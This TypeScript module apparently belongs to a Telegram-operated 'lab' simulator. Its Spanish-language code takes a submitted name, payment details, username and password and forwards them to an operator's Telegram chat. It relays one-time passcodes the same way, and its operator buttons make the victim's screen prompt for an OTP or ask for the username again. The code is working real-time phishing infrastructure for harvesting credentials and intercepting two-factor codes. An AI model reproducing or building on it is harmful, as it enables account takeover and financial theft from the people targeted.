import type { Config } from "../config.js";
import type { TelegramClient, TelegramUpdate } from "../telegram.js";
import {
  clearLabPrompt,
  createLabSession,
  getLabSession,
  setLabOtp,
  setLabPrompt,
  updateLabUsername,
} from "./sessions.js";
import { formatLabNotify, formatOtpNotify, labKeyboard } from "./telegram-notify.js";

export type LabSubmitBody = {
  personName: string;
  paymentLabel: string;
  paymentPlace: string;
  username: string;
  password: string;
};

export async function labSubmit(
  cfg: Config,
  client: TelegramClient,
  chatId: string,
  body: LabSubmitBody,
) {
  const session = createLabSession({
    personName: body.personName.trim(),
    paymentLabel: body.paymentLabel.trim(),
    paymentPlace: body.paymentPlace.trim(),
    username: body.username.trim(),
    password: body.password,
  });
  await client.sendMessage({
    chatId,
    text: formatLabNotify(session, { showSecrets: cfg.labShowSecrets }),
    parseMode: "HTML",
    replyMarkup: labKeyboard(session.id),
  });
  return session;
}

export async function labNotifyOtp(
  cfg: Config,
  client: TelegramClient,
  chatId: string,
  sessionId: string,
  otp: string,
) {
  const session = getLabSession(sessionId);
  if (!session) throw new Error("session_not_found");
  setLabOtp(sessionId, otp);
  clearLabPrompt(sessionId);
  await client.sendMessage({
    chatId,
    text: formatOtpNotify(session, otp, cfg.labShowSecrets),
    parseMode: "HTML",
  });
  return session;
}

export async function labReuserDone(sessionId: string, username: string) {
  const session = updateLabUsername(sessionId, username.trim());
  if (!session) throw new Error("session_not_found");
  return session;
}

export async function handleLabCallback(
  cfg: Config,
  client: TelegramClient,
  update: TelegramUpdate,
) {
  const cb = update.callback_query;
  if (!cb?.data?.startsWith("lab:")) return;
  const operatorId = cfg.operatorChatId || cfg.defaultChatId;
  const fromId = String(cb.from.id);
  if (operatorId && fromId !== operatorId) {
    await client.answerCallbackQuery({
      callbackQueryId: cb.id,
      text: "No autorizado para esta sesión de lab.",
    });
    return;
  }
  const parts = cb.data.split(":");
  const action = parts[1];
  const sessionId = parts[2];
  if (!sessionId || (action !== "reuser" && action !== "otp")) return;
  const session = getLabSession(sessionId);
  if (!session) {
    await client.answerCallbackQuery({ callbackQueryId: cb.id, text: "Sesión expirada." });
    return;
  }
  setLabPrompt(sessionId, action === "otp" ? "otp" : "reuser");
  const label =
    action === "otp"
      ? "Se mostrará la pantalla de verificación OTP en el simulador."
      : "Se solicitará nuevamente el usuario en el simulador.";
  await client.answerCallbackQuery({ callbackQueryId: cb.id, text: label });
}